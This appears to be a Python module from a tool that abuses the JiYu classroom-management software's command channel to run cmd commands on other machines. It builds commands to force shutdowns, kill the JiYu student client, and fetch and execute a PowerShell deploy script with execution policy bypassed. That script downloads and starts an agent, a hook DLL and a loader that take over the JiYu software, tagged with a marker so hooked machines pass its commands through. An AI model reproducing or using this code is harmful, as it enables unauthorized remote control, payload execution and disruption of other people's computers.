"""常用课堂动作 -> 目标机命令。

所有动作最终都通过极域的解码命令通道（命令码 15，等价于 cmd /c）下发，
这样只需维护一条可靠链路，新增功能不用改动协议层。
部署受控端时命令会带 CB_MARK 标记，已装 Hook 的机器见到标记直接放行。
"""

import os
import tempfile
from urllib.parse import quote

POWER = {
    "关机": ("shutdown /s /t 0 /f", True),
    "重启": ("shutdown /r /t 0 /f", True),
    "注销": ("shutdown /l", True),
    "锁屏": ("rundll32.exe user32.dll,LockWorkStation", False),
}

# 部署包文件名（与 ClassBuddy\build.ps1 拷贝到 payload 的一致）
DEPLOY_FILES = ("ClassBuddyAgent.exe", "ClassBuddyHook.dll", "CBLoader.exe")
MARK = "set CB_MARK=1 & "

# 实际部署逻辑放在这个脚本里，由目标机下载后执行。
# 走 HTTP 而不是塞进命令行的原因：DMOC 是单包 UDP，命令太长会被分片/截断。
DEPLOY_PS1 = r"""param([string]$Server,[int]$HttpPort,[int]$Port=47500)
$ErrorActionPreference='SilentlyContinue'
$d="$env:TEMP\ClassBuddy"
New-Item -ItemType Directory -Force -Path $d | Out-Null
"deploy $(Get-Date -Format HH:mm:ss) server=$Server http=$HttpPort agent=$Port" | Out-File "$d\deploy.log"
$b="http://$Server`:$HttpPort"
foreach($n in @('ClassBuddyAgent.exe','ClassBuddyHook.dll','CBLoader.exe')){
  Invoke-WebRequest "$b/$n" -OutFile "$d\$n" -UseBasicParsing
}
if(-not(Test-Path "$d\ClassBuddyAgent.exe")){
  "download failed" | Out-File "$d\deploy.log" -Append
  return
}
"download ok" | Out-File "$d\deploy.log" -Append
Get-Process ClassBuddyAgent -ErrorAction SilentlyContinue | Stop-Process -Force
Start-Sleep -Milliseconds 600
Start-Process "$d\ClassBuddyAgent.exe" -ArgumentList $Server,$Port -WorkingDirectory $d
"""


def deploy_script_path():
    """把部署脚本写到临时目录（HTTP 服务按文件名共享）"""
    d = os.path.join(tempfile.gettempdir(), "ClassKit_deploy")
    os.makedirs(d, exist_ok=True)
    p = os.path.join(d, "deploy.ps1")
    with open(p, "w", encoding="ascii") as f:
        f.write(DEPLOY_PS1)
    return p


def open_url(url):
    """用默认浏览器打开网页"""
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    return 'start "" "%s"' % url


def open_app(path):
    return 'start "" "%s"' % path


def download(url, filename, target_dir=""):
    """下载文件到目标机目录（PowerShell，避免 cmd 的引号问题）。

    target_dir 为空 → 下载到当前用户桌面；
    否则视作目标机上的目录（如 D:\\ 或 C:\\课堂资料），目录不存在会自动创建。
    这个参数只接受目录，不接受「目录 + 文件名」。

    注意：这里刻意不用自定义 PowerShell 变量（如 $d）。命令是经 cmd /c 传给
    powershell -Command 的，自定义变量会在传参阶段被展开成空值；只有
    $env:XXX 这种环境变量表达式能正确求值，所以桌面路径用嵌套 Join-Path。
    """
    name = filename.replace("'", "''")
    src = url.replace("'", "''")
    d = (target_dir or "").strip().strip('"').strip()

    if not d:
        script = ("Invoke-WebRequest -Uri '%s' "
                  "-OutFile (Join-Path (Join-Path $env:USERPROFILE 'Desktop') '%s') "
                  "-UseBasicParsing" % (src, name))
    else:
        d = d.rstrip("\\/")
        if len(d) == 2 and d[1] == ":":      # D: -> D:\
            d += "\\"
        # 盘符根目录本身已存在，不要对它执行 New-Item（会报 path not of a legal form）
        root_only = len(d) == 3 and d[1] == ":" and d[2] in ("\\", "/")
        if d.endswith("\\") or d.endswith("/"):
            full = d + name
        else:
            full = d + "\\" + name
        full = full.replace("'", "''")
        if root_only:
            script = ("Invoke-WebRequest -Uri '%s' -OutFile '%s' -UseBasicParsing"
                      % (src, full))
        else:
            script = ("New-Item -ItemType Directory -Force -Path '%s'|Out-Null; "
                      "Invoke-WebRequest -Uri '%s' -OutFile '%s' -UseBasicParsing"
                      % (d.replace("'", "''"), src, full))
    return 'powershell -NoProfile -ExecutionPolicy Bypass -Command "%s"' % script


def kill_jiyu(extra=""):
    cmd = "taskkill /f /im StudentMain.exe /t"
    if extra:
        cmd += " & " + extra
    return cmd


def build_url(host_ip, port, filename):
    return "http://%s:%d/%s" % (host_ip, port, quote(filename))


def deploy_agent(host_ip, http_port, agent_port=47500):
    """生成部署命令：下载 deploy.ps1 并执行。

    命令刻意保持很短（约 240 字符 / 报文约 1KB）。之前把整个 PowerShell
    脚本编码进命令行，报文 2.5KB 会触发 UDP 分片并被极域截断，导致目标机
    完全没反应。
    """
    url = "http://%s:%d/deploy.ps1" % (host_ip, http_port)
    inner = ("iwr '%s' -OutFile $env:TEMP\\cb_d.ps1 -UseBasicParsing; "
             "& $env:TEMP\\cb_d.ps1 %s %d %d" % (url, host_ip, http_port, agent_port))
    return MARK + ('powershell -NoProfile -ExecutionPolicy Bypass -Command "%s"' % inner)


def stop_agent():
    """停止受控端（保留 Hook，极域仍被接管）"""
    return "taskkill /f /im ClassBuddyAgent.exe /t"


def uninstall_agent():
    """完全卸载：结束 Agent 并删除 %TEMP%\\ClassBuddy"""
    return ("taskkill /f /im ClassBuddyAgent.exe /t & "
            "timeout /t 1 /nobreak >nul & "
            'rmdir /s /q "%TEMP%\\ClassBuddy" 2>nul')